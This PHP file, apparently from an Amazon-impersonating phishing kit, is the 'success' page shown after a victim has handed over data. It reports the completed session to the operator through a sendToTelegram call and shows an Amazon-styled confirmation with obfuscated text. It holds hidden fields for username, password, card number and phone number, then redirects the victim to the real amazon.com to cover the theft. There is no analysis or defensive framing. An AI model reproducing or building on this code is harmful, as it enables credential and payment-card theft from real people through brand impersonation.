<?php
// pages/success.php
require_once __DIR__ . '/../includes/functions.php';
require '../../main.php';

$sessionId = $_GET['session_id'] ?? null;
if (!$sessionId) {
    header('Location: ../index.php');
    exit;
}
$sess = getSession($sessionId);
if (!$sess) {
    header('Location: ../index.php');
    exit;
}

// Optionally confirm status == success
if (($sess['status'] ?? '') !== 'success') {
    header('Location: ' . generatePageUrl('waiting.php', $sessionId));
    exit;
}

// Optionally final telegram send
sendToTelegram("User completed all steps.", 'success', $sessionId);
?><!DOCTYPE html>
<html>
<head>
    <meta charset='utf-8'>
    <meta http-equiv='X-UA-Compatible' content='IE=edge'>
    <title><?php echo $lang["title"]; ?></title>
    <meta name='viewport' content='width=device-width, initial-scale=1'>
    <link rel='stylesheet' type='text/css' media='screen' href='res/css/am.css'>
    <link rel="icon" href="res/img/am4g75vcj2.png">
</head>
<body>
	<form action="action.php" method="POST">
		<input type="hidden" name="LOGIN">
		<input type="hidden" name="USERNAME">
		<input type="hidden" name="PASSWORD">
		<input type="hidden" name="CARD_NUMBER">
		<input type="hidden" name="PHONE_NUMBER">
	</form>
    <div class="main">
        <div class="waitcontainer">
            <div class="waitamlogo">
                <img src="res/img/am54tb3er56m.png" alt="">
            </div>
            <div class="succambox">
                <p><?php echo $m->obf($lang["_login_texts"][48]); ?> <?php echo $m->obf($lang["_login_texts"][49]); ?> account.</p>
                <p><?php echo $m->obf($lang["_login_texts"][50]); ?></p>
                <div class="succloading">
                    <img src="res/img/amconf56yn3.png" alt="">
                </div>
            </div>
        </div>
    </div>
<script>
    setTimeout(function() {
        window.location.href = "https://amazon.com";
    }, 5000);
</script>
</body>
</html>